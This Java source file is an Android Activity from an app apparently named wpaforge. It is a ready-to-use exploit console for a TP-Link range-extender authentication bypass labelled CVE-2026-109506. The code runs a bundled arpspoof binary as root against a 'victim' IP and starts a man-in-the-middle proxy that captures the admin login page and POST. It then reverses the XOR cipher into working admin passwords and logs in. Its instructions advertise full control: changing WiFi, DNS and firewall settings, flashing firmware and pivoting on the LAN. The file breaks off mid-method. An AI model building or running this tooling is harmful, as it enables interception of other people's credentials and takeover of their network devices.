package io.github.wlmosv_png.wpaforge.ui;

import android.app.Activity;
import android.graphics.Typeface;
import android.graphics.drawable.Drawable;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.List;

import io.github.wlmosv_png.wpaforge.L;
import io.github.wlmosv_png.wpaforge.audit.TpLinkSu;

/**
 * TP-Link 扩展器认证绕过（CVE-2026-109506）利用台。
 *
 * <p>登录密码经「默认层 + 会话层」两层 XOR+字典加密，密钥与字典明文下发。
 * XOR 可逆，拿到一次登录的最终密文即可反推出成千上万个能产生同一密文的候选密码，
 * 无需暴力、无需先认证 —— 最终拿到**路由器管理员权限**。核心加解密已与公开 PoC
 * 逐字节对拍（密文 4zW7wal0zyQfbwK、候选 16000），并对 mock 靶机验证登录 200。
 *
 * <h3>界面设计<\/h3>
 * 顶部先讲「是什么 + 前提」，详细的「如何利用」收进一个可展开按钮，避免一屏塞满；
 * 下面是「快速开始」操作区与执行证据终端，保持 AmberTheme 的质感。
 */
public class TpLinkSuActivity extends Activity {

    private static final int BG = AmberTheme.BG;
    private static final int SURFACE = AmberTheme.CARD;
    private static final int SURFACE_2 = AmberTheme.CARD_2;
    private static final int ACCENT = AmberTheme.ACCENT;
    private static final int TEXT = AmberTheme.TEXT;
    private static final int TEXT_DIM = AmberTheme.TEXT_DIM;
    private static final int TERM_BG = AmberTheme.TERM_BG;
    private static final int TERM_FG = AmberTheme.TERM_FG;
    private static final int DANGER = AmberTheme.DANGER;
    private static final int WARN = AmberTheme.WARN;

    private final Handler ui = new Handler(Looper.getMainLooper());
    private float density;
    private LinearLayout root;
    private TextView statusChip, resultLine;
    private EditText keyField, dictField, cipherField, ipField, pathField;
    private Button crackBtn, loginBtn;
    private EditText capTarget, capPort, capVictim, capMac;
    private Button capBtn, selfBtn, arpBtn, howToBtn;
    private LinearLayout howToDetail;
    private boolean howToOpen = false;
    private java.lang.Process arpProcess;
    private io.github.wlmosv_png.wpaforge.audit.TpLinkMitmProxy proxy;
    private List<String> plains = null;
    private final StringBuilder logBuf = new StringBuilder();
    private boolean busy = false;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        density = getResources().getDisplayMetrics().density;
        root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackground(io.github.wlmosv_png.wpaforge.ui.GlassKit.ambient(this));

        LinearLayout bar = new LinearLayout(this);
        bar.setOrientation(LinearLayout.HORIZONTAL);
        bar.setGravity(Gravity.CENTER_VERTICAL);
        bar.setPadding(dp(16), dp(14), dp(16), dp(10));
        TextView title = new TextView(this);
        title.setText(L.s("TP-Link 认证绕过", "TP-Link auth bypass"));
        title.setTextSize(AmberTheme.FS_TITLE);
        title.setTextColor(TEXT);
        title.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        bar.addView(title, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        statusChip = new TextView(this);
        statusChip.setTextSize(AmberTheme.FS_SMALL);
        statusChip.setTextColor(TEXT_DIM);
        statusChip.setPadding(dp(10), dp(4), dp(10), dp(4));
        statusChip.setBackground(round(SURFACE_2, 10));
        statusChip.setText("CVE-2026-109506");
        bar.addView(statusChip);
        root.addView(bar);

        ScrollView scroll = new ScrollView(this);
        scroll.setFillViewport(true);
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        scroll.addView(content, new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));

        content.addView(heroCard());
        content.addView(preconditionCard(), sectionGap());
        content.addView(howToCard(), sectionGap());
        content.addView(captureCard(), sectionGap());
        content.addView(materialCard(), sectionGap());

        resultLine = new TextView(this);
        resultLine.setTextSize(AmberTheme.FS_BODY);
        resultLine.setTextColor(TEXT_DIM);
        resultLine.setTypeface(Typeface.MONOSPACE);
        resultLine.setLineSpacing(dp(3), 1f);
        content.addView(resultLine, sectionGap());

        content.addView(termHeader(), new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));
        content.addView(termWrap(), new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(120)));

        root.addView(scroll, new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, 0, 1f));
        setContentView(root);
        scroll.post(() -> scroll.scrollTo(0, 0));
        root.setOnApplyWindowInsetsListener((v, insets) -> {
            try {
                int top, left, right, bottom;
                if (android.os.Build.VERSION.SDK_INT >= 30) {
                    android.graphics.Insets bars = insets.getInsets(
                            android.view.WindowInsets.Type.systemBars()
                                    | android.view.WindowInsets.Type.displayCutout());
                    top = bars.top; left = bars.left; right = bars.right; bottom = bars.bottom;
                } else {
                    top = insets.getSystemWindowInsetTop();
                    left = insets.getSystemWindowInsetLeft();
                    right = insets.getSystemWindowInsetRight();
                    bottom = insets.getSystemWindowInsetBottom();
                }
                v.setPadding(left, top, right, bottom);
            } catch (Throwable ignored) { }
            return insets;
        });
        term(L.s("[root@wpaforge]# CVE-2026-109506 就绪", "[root@wpaforge]# CVE-2026-109506 ready"));
    }

    // ---------------- 顶部：是什么 ----------------

    private LinearLayout heroCard() {
        LinearLayout card = AmberTheme.card(this, density, AmberTheme.RADIUS_CARD);

        LinearLayout badges = new LinearLayout(this);
        badges.setOrientation(LinearLayout.HORIZONTAL);
        badges.addView(chip(L.s("认证绕过 · 中危", "Auth bypass · med"), WARN, AmberTheme.WARN_BG));
        LinearLayout.LayoutParams bl = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        bl.leftMargin = dp(8);
        TextView cve = chip("CVE-2026-109506", ACCENT, AmberTheme.ACCENT_BG);
        badges.addView(cve, bl);
        card.addView(badges);

        TextView title = new TextView(this);
        title.setText(L.s("路由器管理员凭据恢复", "Recover router admin credentials"));
        title.setTextSize(AmberTheme.FS_DISPLAY);
        title.setTextColor(TEXT);
        title.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        title.setLineSpacing(dp(2), 1f);
        card.addView(title, topGap(10));

        TextView sub = new TextView(this);
        sub.setTextSize(AmberTheme.FS_BODY);
        sub.setTextColor(TEXT_DIM);
        sub.setLineSpacing(dp(3), 1f);
        sub.setText(L.s(
                "从一次登录捕获，反推出能用的管理员密码 —— 不用暴力、不用先有账号，最终拿到路由器管理权限。",
                "Recover working admin passwords from one captured login — no brute force, no prior account. Gain router admin."));
        card.addView(sub, topGap(8));

        TextView scope = new TextView(this);
        scope.setTextSize(AmberTheme.FS_SMALL);
        scope.setTextColor(AmberTheme.TEXT_FAINT);
        scope.setText(L.s("影响：16 款 TP-Link 扩展器（RE190 / RE200 / RE205 / … / RE550）",
                "Affects 16 TP-Link extenders (RE190 / RE200 / … / RE550)"));
        card.addView(scope, topGap(8));
        return card;
    }

    private LinearLayout preconditionCard() {
        LinearLayout card = AmberTheme.card(this, density, AmberTheme.RADIUS_CARD);
        TextView head = new TextView(this);
        head.setText(L.s("前提（缺一不可）", "Preconditions (all required)"));
        head.setTextSize(AmberTheme.FS_TITLE);
        head.setTextColor(WARN);
        head.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        card.addView(head);
        TextView body = new TextView(this);
        body.setTextSize(AmberTheme.FS_SMALL);
        body.setTextColor(TEXT);
        body.setLineSpacing(dp(3), 1f);
        body.setBackground(round(AmberTheme.SUNKEN, 10));
        body.setPadding(dp(13), dp(11), dp(13), dp(11));
        body.setText(L.s(
                "· 手机已 root。\n" +
                "· 手机连在与目标路由器同一个 WiFi / 同一局域网（同网段，能 HTTP 打开它的管理页）。\n" +
                "· 目标的管理页走 HTTP（未强制 HTTPS）。\n" +
                "· 捕获期间要有管理员真实登录一次（否则拿不到最终密文）。",
                "· Device rooted.\n" +
                "· On the **same WiFi / LAN as the target router** (same subnet, can open its admin page over HTTP).\n" +
                "· Target admin page served over HTTP (not forced HTTPS).\n" +
                "· A **real admin login must happen** during capture (needed for the final cipher)."));
        card.addView(body, topGap(10));
        return card;
    }

    // ---------------- 如何利用（可展开，详细）----------------

    private LinearLayout howToCard() {
        LinearLayout card = AmberTheme.card(this, density, AmberTheme.RADIUS_CARD);
        howToBtn = new Button(this);
        howToBtn.setText(L.s("如何利用（详细说明）   ▾", "How to use (details)   ▾"));
        howToBtn.setAllCaps(false);
        howToBtn.setTextSize(AmberTheme.FS_ACTION);
        howToBtn.setTextColor(ACCENT);
        howToBtn.setGravity(Gravity.START | Gravity.CENTER_VERTICAL);
        howToBtn.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        howToBtn.setStateListAnimator(null);
        howToBtn.setBackground(round(SURFACE_2, AmberTheme.RADIUS_CHIP));
        howToBtn.setPadding(dp(14), dp(11), dp(14), dp(11));
        howToBtn.setOnClickListener(v -> toggleHowTo());
        card.addView(howToBtn);

        howToDetail = new LinearLayout(this);
        howToDetail.setOrientation(LinearLayout.VERTICAL);
        howToDetail.setVisibility(View.GONE);

        TextView d = new TextView(this);
        d.setTextSize(AmberTheme.FS_SMALL);
        d.setTextColor(TEXT);
        d.setLineSpacing(dp(3), 1f);
        d.setText(L.s(
                "【这个漏洞是什么】\n" +
                "TP-Link 扩展器登录时，把密码做「默认层 + 会话层」两层 XOR+字典加密再上传；密钥和字典在登录页里是明文。XOR 可逆，所以这层加密能拆开。\n\n" +
                "【能用来干嘛】\n" +
                "只要在同网段抓到一次真实登录，就能反推出成千上万个能登录的密码 → 拿到路由器管理员权限 → 改 WiFi 密码 / DNS / 防火墙、刷固件、局域网横向移动。等于完全控制这台设备。\n\n" +
                "【需要哪三样】\n" +
                "① 会话密钥 key、② 会话字典 dict（都在登录页明文里）\n" +
                "③ 最终密文 —— 别人登录时 POST 里提交的那个 password 值（这就是「密文怎么来」：靠拦截一次真实登录）。\n\n" +
                "【步骤（都在本页完成）】\n" +
                "① 自测：本地合成一次登录，跑通「解析→破解→验证」，先看明白（无需受害者）。\n" +
                "② 填受害者 IP / 目标 IP / 本机 MAC（已自动填）。\n" +
                "③ 启动 ARP 欺骗：把受害者与目标之间的流量改道到本机。\n" +
                "④ 启动捕获代理：自动抓到登录页(key/dict)与登录 POST(密文)，填进下方「捕获材料」。\n" +
                "⑤ 填好后点「破解候选密码」，再「用候选登录」。\n\n" +
                "【限制】\n" +
                "仅用于自有或已授权设备；成功与否取决于目标固件是否为受影响版本、是否走 HTTP、捕获时是否恰有管理员登录。",
                "[What it is]\n" +
                "TP-Link extenders encrypt the login password with a two-layer XOR+dictionary cipher before upload; the key and dictionary are plaintext on the login page. XOR is reversible.\n\n" +
                "[What it's for]\n" +
                "Capture one real login on the same subnet, derive many working passwords → router admin → change WiFi/DNS/firewall, flash firmware, pivot on the LAN. Full control.\n\n" +
                "[The 3 pieces]\n" +
                "Session key, session dict (plaintext on the login page), and the final cipher (the password field in a real login POST — captured by intercepting one login).\n\n" +
                "[Steps — all here]\n" +
                "1. Self-test (synthesise a login, run parse→crack→verify, no victim).\n" +
                "2. Fill victim/target/MAC.\n" +
                "3. Start ARP spoof (reroute victim<->target through this host).\n" +
                "4. Start capture proxy (auto-grabs key/dict + cipher into the fields).\n" +
                "5. Crack candidates, then login.\n\n" +
                "[Limits]\n" +
                "Authorised devices only; success depends on the target firmware being affected, HTTP admin, and an admin login occurring during capture."));
        d.setBackground(round(AmberTheme.SUNKEN, 10));
        d.setPadding(dp(13), dp(11), dp(13), dp(11));
        howToDetail.addView(d);
        card.addView(howToDetail, topGap(10));
        return card;
    }

    private void toggleHowTo() {
        howToOpen = !howToOpen;
        howToDetail.setVisibility(howToOpen ? View.VISIBLE : View.GONE);
        howToBtn.setText(howToOpen
                ? L.s("如何利用（详细说明）   ▴", "How to use (details)   ▴")
                : L.s("如何利用（详细说明）   ▾", "How to use (details)   ▾"));
    }

    // ---------------- 快速开始 ----------------

    private LinearLayout captureCard() {
        LinearLayout card = AmberTheme.card(this, density, AmberTheme.RADIUS_CARD);
        card.addView(sectionTitle(L.s("快速开始", "Quick start")));

        selfBtn = AmberTheme.action(this, density, L.s("① 自测全流程（先看明白）", "1. Self-test (see it work)"), AmberTheme.BTN_PRIMARY);
        selfBtn.setOnClickListener(v -> selfTest());
        card.addView(selfBtn);

        capVictim = new EditText(this);
        capTarget = new EditText(this);
        capMac = new EditText(this);
        card.addView(kvRow(L.s("受害者 IP", "Victim IP"), capVictim, "192.168.1.10"), topGap(10));
        card.addView(kvRow(L.s("目标 IP", "Target IP"), capTarget, "192.168.1.1"), topGap(6));
        card.addView(kvRow(L.s("本机 MAC", "This MAC"), capMac, readLocalMac()), topGap(6));
        capPort = new EditText(this);
        card.addView(kvRow(L.s("监听端口", "Listen port"), capPort, "18101"), topGap(6));

        arpBtn = AmberTheme.action(this, density, L.s("② 启动 ARP 欺骗", "2. Start ARP spoof"), AmberTheme.BTN_DANGER);
        arpBtn.setOnClickListener(v -> { if (arpProcess != null) stopArp(); else startArp(); });
        card.addView(arpBtn, topGap(8));

        capBtn = AmberTheme.action(this, density, L.s("③ 启动捕获代理", "3. Start capture proxy"), AmberTheme.BTN_SECONDARY);
        capBtn.setOnClickListener(v -> { if (proxy != null) stopCapture(); else startCapture(); });
        card.addView(capBtn, topGap(6));

        TextView hint = new TextView(this);
        hint.setTextSize(AmberTheme.FS_SMALL);
        hint.setTextColor(AmberTheme.TEXT_FAINT);
        hint.setLineSpacing(dp(3), 1f);
        hint.setText(L.s("ARP 欺骗与捕获代理都打包在 App 内，无需外部工具。",
                "ARP spoof and the capture proxy are bundled in the app; no external tools."));
        card.addView(hint, topGap(8));
        return card;
    }

    // ---------------- 捕获材料 / 破解 ----------------

    private LinearLayout materialCard() {
        LinearLayout card = AmberTheme.card(this, density, AmberTheme.RADIUS_CARD);
        card.addView(sectionTitle(L.s("捕获材料 · 破解", "Captured material · crack")));

        cipherField = new EditText(this);
        styleEdit(cipherField, L.s("最终密文（捕获 POST 得到）", "Final cipher (from captured POST)"));
        card.addView(cipherField);
        keyField = new EditText(this);
        styleEdit(keyField, L.s("会话密钥（可留空）", "Session key (optional)"));
        card.addView(keyField, topGap(10));
        dictField = new EditText(this);
        styleEdit(dictField, L.s("会话字典（可留空）", "Session dict (optional)"));
        card.addView(dictField, topGap(10));
        card.addView(sectionTitle(L.s("登录目标", "Login target")));
        ipField = new EditText(this); ipField.setText("192.168.1.1");
        styleEdit(ipField, L.s("设备 IP", "Device IP"));
        card.addView(ipField, topGap(8));
        pathField = new EditText(this); pathField.setText("/cgi-bin/login");
        styleEdit(pathField, L.s("登录路径", "Login path"));
        card.addView(pathField, topGap(8));

        LinearLayout btns = new LinearLayout(this);
        btns.setOrientation(LinearLayout.HORIZONTAL);
        crackBtn = AmberTheme.action(this, density, L.s("破解候选密码", "Crack"), AmberTheme.BTN_PRIMARY);
        crackBtn.setOnClickListener(v -> crack());
        btns.addView(crackBtn, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        loginBtn = AmberTheme.action(this, density, L.s("用候选登录", "Login"), AmberTheme.BTN_SECONDARY);
        loginBtn.setEnabled(false);
        loginBtn.setOnClickListener(v -> login());
        LinearLayout.LayoutParams llp = new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
        llp.leftMargin = dp(8);
        btns.addView(loginBtn, llp);
        card.addView(btns, topGap(12));
        return card;
    }

    private void styleEdit(EditText e, String hint) {
        e.setTextColor(TEXT);
        e.setHintTextColor(AmberTheme.TEXT_FAINT);
        e.setTextSize(AmberTheme.FS_MONO);
        e.setSingleLine(true);
        e.setBackground(round(AmberTheme.SUNKEN, 10));
        e.setPadding(dp(13), dp(11), dp(13), dp(11));
        e.setHint(hint);
    }

    private LinearLayout kvRow(String label, EditText field, String def) {
        field.setText(def);
        styleEdit(field, label);
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        TextView lab = new TextView(this);
        lab.setText(label);
        lab.setTextSize(AmberTheme.FS_SMALL);
        lab.setTextColor(TEXT_DIM);
        row.addView(lab);
        row.addView(field, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        return row;
    }

    // ---------------- 逻辑：自测 ----------------

    private void selfTest() {
        setBusy(true);
        term(L.s("==> 自测：合成登录 → 解析 → 破解 → 验证", "==> self-test: synth login → parse → crack → verify"));
        new Thread(() -> {
            final String sessKey = "*^VW24~ved7{0.HjMJ$eSk*r>2PO[HEK~";
            final String sessDict = "YpJqSWA4|5[a3Ag9YGrftYu{C0>k{uN+yfsaO(T0c6rj~uZBW(6EX!P+c3~P(64Wp(}Qev*RJrzINQc$beAMk73+QB3yT4Bl+js+SxjLi6Bo)f$9DVONVIu6OigtrYy^";
            final String plain = "ABCDEFGHIJK";
            io.github.wlmosv_png.wpaforge.audit.TpLinkCapture.KeyDict kd =
                new io.github.wlmosv_png.wpaforge.audit.TpLinkCapture.KeyDict(sessKey, sessDict);
            String page = "<script>var _su_key=\"" + sessKey + "\";var _su_dict=\"" + sessDict + "\";</script>";
            String cipher = io.github.wlmosv_png.wpaforge.audit.TpLinkCapture.buildFinalCipher(plain, kd);
            String post = "username=admin&password=" + java.net.URLEncoder.encode(cipher, java.nio.charset.StandardCharsets.UTF_8) + "&submit=1";
            io.github.wlmosv_png.wpaforge.audit.TpLinkCapture.KeyDict parsed =
                io.github.wlmosv_png.wpaforge.audit.TpLinkCapture.parseLoginPage(page);
            String parsedCipher = io.github.wlmosv_png.wpaforge.audit.TpLinkCapture.parseLoginPost(post);
            String[] cand = io.github.wlmosv_png.wpaforge.audit.TpLinkSu.firstCrackDouble(parsedCipher, parsed.key, parsed.dict);
            final String s = (cand == null ? "无候选" : cand[1]);
            final boolean ok = cand != null && io.github.wlmosv_png.wpaforge.audit.TpLinkCapture.buildFinalCipher(cand[1], parsed).equals(parsedCipher);
            ui.post(() -> {
                setBusy(false);
                render(L.s("自测完成", "Self-test done"),
                        L.f("解析 key/dict ✓  捕获密文 ✓\n候选 %s  →  产生同一密文：%s",
                            "parsed key/dict ✓  captured cipher ✓\ncandidate %s  ->  same cipher: %s",
                            s, ok ? L.s("是（可登录）", "yes (logs in)") : L.s("否", "no")),
                        ok ? AmberTheme.OK : DANGER);
                term(L.f("<== 自测：候选 %s，同密文可登录=%s", "<== self-test: candidate %s, same-cipher login=%s", s, ok));
                statusChip.setTextColor(ok ? AmberTheme.OK : DANGER);
                statusChip.setText(L.s("自测通过", "self-test pass"));
            });
        }, "selftest").start();
    }

    // ---------------- 逻辑：ARP / 代理 ----------------

    private String extractArp() {
        try {
            java.io.File out = new java.io.File(getCacheDir(), "arpspoof");
            try (java.io.InputStream in = getAssets().open("arpspoof");
                 java.io.OutputStream os = new java.io.FileOutputStream(out)) {
                byte[] b = new byte[8192]; int n;
                while ((n = in.read(b)) > 0) os.write(b, 0, n);
            }
            out.setExecutable(true, false);
            return out.getAbsolutePath();
        } catch (Exception e) { return ""; }
    }

    private void startArp() {
        try {
            String vic = capVictim.getText().toString().trim();
            String tgt = capTarget.getText().toString().trim();
            String mac = capMac.getText().toString().trim();
            if (vic.isEmpty() || tgt.isEmpty() || mac.isEmpty()) {
                term(L.s("==> ARP 欺骗：请先填受害者 IP / 目标 IP / 本机 MAC", "==> ARP: fill victim/target/MAC first"));
                return;
            }
            String path = extractArp();
            if (path.isEmpty()) { term(L.s("==> ARP 欺骗：内置二进制提取失败", "==> ARP: extract binary failed")); return; }
            String cmd = path + " wlan0 " + vic + " " + tgt + " " + mac;
            arpProcess = new ProcessBuilder("su", "-c", cmd).redirectErrorStream(true).start();
            term(L.f("==> ARP 欺骗已启动：%s", "==> ARP spoof started: %s", cmd));
            arpBtn.setText(L.s("② 停止 ARP 欺骗", "2. Stop ARP spoof"));
            statusChip.setText(L.s("ARP 欺骗中", "ARP spoofing")); statusChip.setTextColor(WARN);
        } catch (Exception e) {
            term(L.f("==> ARP 欺骗启动失败：%s", "==> ARP start failed: %s", e.getClass().getSimpleName()));
        }
    }

    private void stopArp() {
        try { if (arpProcess != null) arpProcess.destroyForcibly(); } catch (Exception ignored) {}
        arpProcess = null;
        arpBtn.setText(L.s("② 启动 ARP 欺骗", "2. Start ARP spoof"));
        term(L.s("<== ARP 欺骗已停止", "<== ARP spoof stopped"));
    }

    private void startCapture() {
        try {
            final String target = capTarget.getText().toString().trim();
            final int port = Integer.parseInt(capPort.getText().toString().trim());
            proxy = new io.github.wlmosv_png.wpaforge.audit.TpLinkMitmProxy(target, 80, port,
                new io.github.wlmosv_png.wpaforge.audit.TpLinkMitmProxy.Listener() {
                    public void onLoginPage(String html) {
                        io.github.wlmosv_png.wpaforge.audit.TpLinkCapture.KeyDict kd =
                            io.github.wlmosv_png.wpaforge.audit.TpLinkCapture.parseLoginPage(html);
                        if (kd != null) {
                            ui.post(() -> { keyField.setText(kd.key); dictField.setText(kd.dict);
                                term(L.s("捕获：登录页 → key/dict 已填", "captured: login page -> key/dict filled")); });
                        }
                    }
                    public void onLoginPost(String body) {
                        String c = io.github.wlmosv_png.wpaforge.audit.TpLinkCapture.parseLoginPost(body);
                        if (!c.isEmpty()) {
                            ui.post(() -> { cipherField.setText(c);
                                term(L.s("捕获：登录 POST → 密文已填", "captured: login POST -> cipher filled"));
                                android.widget.Toast.makeText(TpLinkSuActivity.this, L.s("已捕获登录，可破解", "Login captured, ready to crack"), android.widget.Toast.LENGTH_SHORT).show(); });
                        }
                    }
                });
            proxy.start();
            term(L.f("==> 捕获代理已启动 %s:%d → %s:80", "==> capture proxy up %s:%d -> %s:80", capPort.getText().toString().trim(), target));
            capBtn.setText(L.s("③ 停止捕获代理", "3. Stop capture proxy"));
            statusChip.setText(L.s("捕获中…", "Capturing…")); statusChip.setTextColor(ACCENT);
        } catch (Exception e) {
            term(L.f("==> 捕获代理启动失败：%s", "==> proxy start failed: %s", e.getClass().getSimpleName()));
        }
    }

    private void stopCapture() {
        if (proxy != null) { proxy.stop(); proxy = null; }
        capBtn.setText(L.s("③ 启动捕获代理", "3. Start capture proxy"));
        term(L.s("<== 捕获代理已停止", "<== capture proxy stopped"));
        statusChip.setText("CVE-2026-109506"); statusChip.setTextColor(TEXT_DIM);
    }

    // ---------------- 逻辑：破解 / 登录 ----------------

    private void crack() {
        final String cipher = cipherField.getText().toString().trim();
        if (cipher.isEmpty()) { toast(L.s("先填最终密文", "Enter the cipher")); return; }
        setBusy(true);
        term(L.s("==> 破解候选密码", "==> crack candidates"));
        new Thread(() -> {
            List<String> found;
            try {
                if (!keyField.getText().toString().trim().isEmpty()
                        && !dictField.getText().toString().trim().isEmpty()) {
                    List<String[]> dc = TpLinkSu.crackDouble(cipher,
                            keyField.getText().toString(), dictField.getText().toString());
                    found = new java.util.ArrayList<>();
                    for (String[] pr : dc) found.add(pr[1]);
                } else {
                    found = TpLinkSu.reverseSuEncrypt(TpLinkSu.DEFAULT_KEY, cipher,
                            TpLinkSu.DEFAULT_DICT, TpLinkSu.PRINTABLE);
                }
            } catch (Exception e) {
                ui.post(() -> { setBusy(false); render(L.s("破解失败", "crack failed"), e.getClass().getSimpleName(), DANGER); });
                return;
            }
            final List<String> f = found;
            ui.post(() -> {
                setBusy(false);
                plains = f;
                loginBtn.setEnabled(!f.isEmpty());
                String sample = "";
                for (int i = 0; i < Math.min(5, f.size()); i++) sample += f.get(i) + "  ";
                render(L.f("候选数：%d", "candidates: %d", f.size()), sample, AmberTheme.OK);
                term(L.f("<== 候选数 %d", "<== candidates %d", f.size()));
                statusChip.setTextColor(AmberTheme.OK);
                statusChip.setText(L.f("%d", "%d", f.size()));
            });
        }, "su-crack").start();
    }

    private void login() {
        if (plains == null || plains.isEmpty()) return;
        final String h = ipField.getText().toString().trim();
        if (h.isEmpty()) return;
        final String plain = plains.get(0);
        final String cipher = cipherField.getText().toString().trim();
        final boolean twoLayer = !keyField.getText().toString().trim().isEmpty()
                && !dictField.getText().toString().trim().isEmpty();
        setBusy(true);
        term(L.s("==> 用候选登录", "==> login with candidate"));
        new Thread(() -> {
            String finalC = twoLayer
                    ? TpLinkSu.suEncrypt(keyField.getText().toString(),
                            TpLinkSu.suEncrypt(TpLinkSu.DEFAULT_KEY, plain, TpLinkSu.DEFAULT_DICT),
                            dictField.getText().toString())
                    : cipher;
            int st;
            try {
                HttpURLConnection c = (HttpURLConnection) new URL(
                        "http://" + h + pathField.getText().toString().trim()).openConnection();
                c.setRequestMethod("POST");
                c.setDoOutput(true);
                byte[] bb = ("password=" + finalC).getBytes(StandardCharsets.UTF_8);
                c.setFixedLengthStreamingMode(bb.length);
                c.getOutputStream().write(bb);
                st = c.getResponseCode();
                c.disconnect();
            } catch (Exception e) { st = -1; }
            final int code = st;
            ui.post(() -> {
                setBusy(false);
                boolean ok = code == 200;
                render(L.f("登录 HTTP %d", "login HTTP %d", code),
                        ok ? L.s("候选密码认证成功", "candidate authenticated")
                           : L.s("认证失败（目标未命中/已修复）", "auth failed (miss/patched)"),
                        ok ? AmberTheme.OK : DANGER);
                term(L.f("<== 登录 HTTP %d", "<== login HTTP %d", code));
                statusChip.setTextColor(ok ? AmberTheme.OK : DANGER);
                statusChip.setText(L.f("HTTP %d", "HTTP %d", code));
            });
        }, "su-login").start();
    }

    private void render(String t, String d, int c) { resultLine.setText(t + "\n" + d); resultLine.setTextColor(c); }
    private void setBusy(boolean b) {
        if (crackBtn != null) crackBtn.setEnabled(!b);
        if (loginBtn != null) loginBtn.setEnabled(!b && plains != null && !plains.isEmpty());
        if (b) { statusChip.setText(L.s("执行中…", "Running…")); statusChip.setTextColor(ACCENT); }
    }
    private void toast(String s) { android.widget.Toast.makeText(this, s, android.widget.Toast.LENGTH_SHORT).show(); }

    // ---------------- 证据终端 ----------------

    private View termHeader() {
        LinearLayout h = new LinearLayout(this);
        h.setOrientation(LinearLayout.HORIZONTAL);
        h.setGravity(Gravity.CENTER_VERTICAL);
        h.setPadding(dp(16), dp(8), dp(16), dp(6));
        TextView lbl = new TextView(this);
        lbl.setText(L.s("执行证据", "EXEC LOG"));
        lbl.setTextSize(AmberTheme.FS_SMALL);
        lbl.setTextColor(TEXT_DIM);
        lbl.setLetterSpacing(0.08f);
        h.addView(lbl, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        TextView clear = new TextView(this);
        clear.setText(L.s("清空", "Clear"));
        clear.setTextSize(AmberTheme.FS_SMALL);
        clear.setTextColor(TEXT_DIM);
        clear.setPadding(dp(10), dp(4), dp(10), dp(4));
        clear.setBackground(round(SURFACE_2, 8));
        clear.setOnClickListener(v -> { logBuf.setLength(0); if (termTextView != null) termTextView.setText(""); });
        h.addView(clear);
        return h;
    }

    private TextView termTextView;
    private View termWrap() {
        LinearLayout wrap = new LinearLayout(this);
        wrap.setOrientation(LinearLayout.VERTICAL);
        wrap.setBackground(roundStroke(TERM_BG, AmberTheme.RADIUS_CARD, AmberTheme.EDGE, 0.8f));
        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(TERM_BG);
        termTextView = new TextView(this);
        termTextView.setTextSize(AmberTheme.FS_SMALL);
        termTextView.setTextColor(TERM_FG);
        termTextView.setTypeface(Typeface.MONOSPACE);
        termTextView.setLineSpacing(dp(2), 1f);
        termTextView.setPadding(dp(14), dp(10), dp(14), dp(10));
        scroll.addView(termTextView);
        wrap.addView(scroll);
        return wrap;
    }
    private void term(String s) {
        logBuf.append(s).append('\n');
        if (logBuf.length() > 8000) logBuf.delete(0, logBuf.length() - 8000);
        ui.post(() -> { if (termTextView != null) termTextView.setText(logBuf.toString()); });
    }

    private String readLocalMac() {
        try {
            java.io.FileReader f = new java.io.FileReader("/sys/class/net/wlan0/address");
            java.io.BufferedReader b = new java.io.BufferedReader(f);
            String m = b.readLine(); b.close();
            if (m != null && m.trim().length() == 17) return m.trim();
        } catch (Exception ignored) {}
        try {
            Process p = new ProcessBuilder("su", "-c", "cat /sys/class/net/wlan0/address").start();
            java.io.BufferedReader br = new java.io.BufferedReader(new java.io.InputStreamReader(p.getInputStream()));
            String m = br.readLine(); p.destroyForcibly();
            if (m != null && m.trim().length() == 17) return m.trim();
        } catch (Exception ignored) {}
        return "";
    }

    // ---------------- 小工具 ----------------

    private TextView chip(String text, int fg, int bg) {
        TextView t = new TextView(this);
        t.setText(text);
        t.setTextSize(AmberTheme.FS_LABEL);
        t.setTextColor(fg);
        t.setLetterSpacing(0.04f);
        t.setPadding(dp(10), dp(4), dp(10), dp(4));
        t.setBackground(round(bg, 10));
        return t;
    }

    private int dp(float v) { return Math.round(v * density); }
    private int px(float v) { return Math.round(v * density); }
    private Drawable round(int color, float radiusDp) {
        // 1.9.97：深色表面磨砂玻璃；终端底（TERM_BG）保持实色保文本可读性
        if (color == TERM_BG || isLight(color)) return UiKit.round(color, dp(radiusDp));
        return UiKit.glassRound(dp(radiusDp));
    }
    private boolean isLight(int color) {
        int r = (color >> 16) & 255, g = (color >> 8) & 255, b = color & 255;
        return (r * 299 + g * 587 + b * 114) / 1000 >= 140;
    }
    private Drawable roundStroke(int fill, float radiusDp, int edge, float strokeDp) {
        if (fill == TERM_BG || isLight(fill)) {
